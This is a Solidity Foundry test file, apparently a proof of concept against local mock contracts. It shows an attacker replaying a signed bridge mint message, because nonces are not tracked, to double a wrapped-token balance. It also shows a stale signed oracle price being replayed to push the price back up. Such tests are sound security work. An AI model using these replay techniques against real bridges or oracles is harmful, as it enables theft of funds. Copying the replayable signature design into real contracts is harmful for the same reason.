// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";

import {MockUSDC} from "../contracts/MockUSDC.sol";
import {WrappedUSDX} from "../contracts/WrappedUSDX.sol";
import {SpotOracle} from "../contracts/SpotOracle.sol";
import {RelayerBridge} from "../contracts/RelayerBridge.sol";

contract AttackTest is Test {
    uint256 private constant SIGNER_PK = 0xA11CE;
    uint256 private constant USDC_UNIT = 1e6;

    WrappedUSDX internal wrappedUsdx;
    SpotOracle internal oracle;
    RelayerBridge internal bridge;

    address internal signer;
    address internal attacker;

    bytes32 private constant MINT_TYPEHASH = keccak256("UNIVERSAL_MINT");
    bytes32 private constant PRICE_TYPEHASH = keccak256("UNIVERSAL_PRICE");

    function setUp() public {
        signer = vm.addr(SIGNER_PK);
        attacker = makeAddr("attacker");

        // We omit the underlying USDC backing to highlight the replay bug directly.
        wrappedUsdx = new WrappedUSDX(new MockUSDC(address(this)), address(this));
        oracle = new SpotOracle(address(this), 1e18);
        bridge = new RelayerBridge(wrappedUsdx, oracle, address(this), signer);

        wrappedUsdx.setBridge(address(bridge));
        oracle.setRelayer(address(bridge));
    }

    function testMintReplayAndOracleReplay() public {
        // Relayer broadcasts a high price due to a temporary depeg.
        uint256 highPrice = 2e18;
        uint256 highExpiry = block.timestamp + 1 days;
        bytes memory highPriceSig = _signPrice(highPrice, highExpiry);
        bridge.pushPrice(highPrice, highExpiry, highPriceSig);

        // Oracle is later corrected back to fair value.
        uint256 normalExpiry = block.timestamp + 1 days;
        bytes memory normalSig = _signPrice(1e18, normalExpiry);
        bridge.pushPrice(1e18, normalExpiry, normalSig);
        (uint256 spot,) = oracle.readPrice();
        assertEq(spot, 1e18, "price should be reset to 1.0");

        // Attacker replays the same bridge mint message due to missing nonce tracking.
        uint256 nonce = 42;
        uint256 bridgedAmount = 1_000_000 * USDC_UNIT;
        bytes memory mintSig = _signMint(attacker, bridgedAmount, nonce);

        vm.startPrank(attacker);
        bridge.mintFromRemote(attacker, bridgedAmount, nonce, mintSig);
        bridge.mintFromRemote(attacker, bridgedAmount, nonce, mintSig); // replay
        vm.stopPrank();

        assertEq(
            wrappedUsdx.balanceOf(attacker),
            bridgedAmount * 2,
            "attacker doubled wrapped balance via replay"
        );

        // Attacker replays the stale high price to inflate valuation on demand.
        vm.warp(block.timestamp + 10 minutes);
        vm.prank(attacker);
        bridge.pushPrice(highPrice, highExpiry, highPriceSig);
        (spot,) = oracle.readPrice();
        assertEq(spot, highPrice, "price manipulated back to 2.0");
    }

    function _signMint(address to, uint256 amount, uint256 nonce) internal returns (bytes memory) {
        bytes32 digest =
            keccak256(abi.encodePacked(MINT_TYPEHASH, address(bridge), to, amount, nonce));
        digest = keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", digest));

        (uint8 v, bytes32 r, bytes32 s) = vm.sign(SIGNER_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _signPrice(uint256 price, uint256 expiry) internal returns (bytes memory) {
        bytes32 digest =
            keccak256(abi.encodePacked(PRICE_TYPEHASH, address(bridge), price, expiry));
        digest = keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", digest));

        (uint8 v, bytes32 r, bytes32 s) = vm.sign(SIGNER_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
